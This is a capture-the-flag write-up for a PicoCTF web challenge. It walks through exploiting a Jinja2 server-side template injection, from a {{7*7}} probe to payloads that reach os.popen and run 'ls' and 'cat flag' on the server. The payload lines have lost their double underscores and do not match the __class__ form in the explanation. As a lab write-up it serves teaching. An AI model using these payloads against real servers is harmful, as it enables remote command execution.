# Server Side Template Injection (SSTI) — PicoCTF

## Info
- **Platform** : PicoCTF
- **Category** : Web Exploitation
- **Vulnerability** : Server Side Template Injection (SSTI)
- **Date** : 2026-06-20

## Description
A developer built a website where users can post announcements.
The user input was directly passed into a Jinja2 template without
sanitization, allowing code execution on the server.

## Steps

### 1. Detect the template engine
Injected into the announcement field:{{7*7}}
Result : `49` → Jinja2 confirmed, the input is executed as code.

### 2. List files on the server
{{config.class.init.globals['os'].popen('ls').read()}}
Result : pycache app.py flag requirements.txt
A file named `flag` is present in the current directory.

### 3. Read the flag
{{config.class.init.globals['os'].popen('cat flag').read()}}
Result : `picoCTF{...}` ✓

## Explanation
Jinja2 uses `{{ }}` to execute expressions. When user input is
inserted directly into a template, an attacker can inject Python
code. By navigating through Python's internal objects
(`__class__` → `__init__` → `__globals__`), we can access the
`os` library and execute system commands.

## What I learned
- How to detect SSTI with `{{7*7}}`
- How to navigate Python internal objects to reach `os`
- How to execute system commands via `os.popen().read()`
- Never insert raw user input into a template

## Tools used
- Web browser
- PicoCTF instance
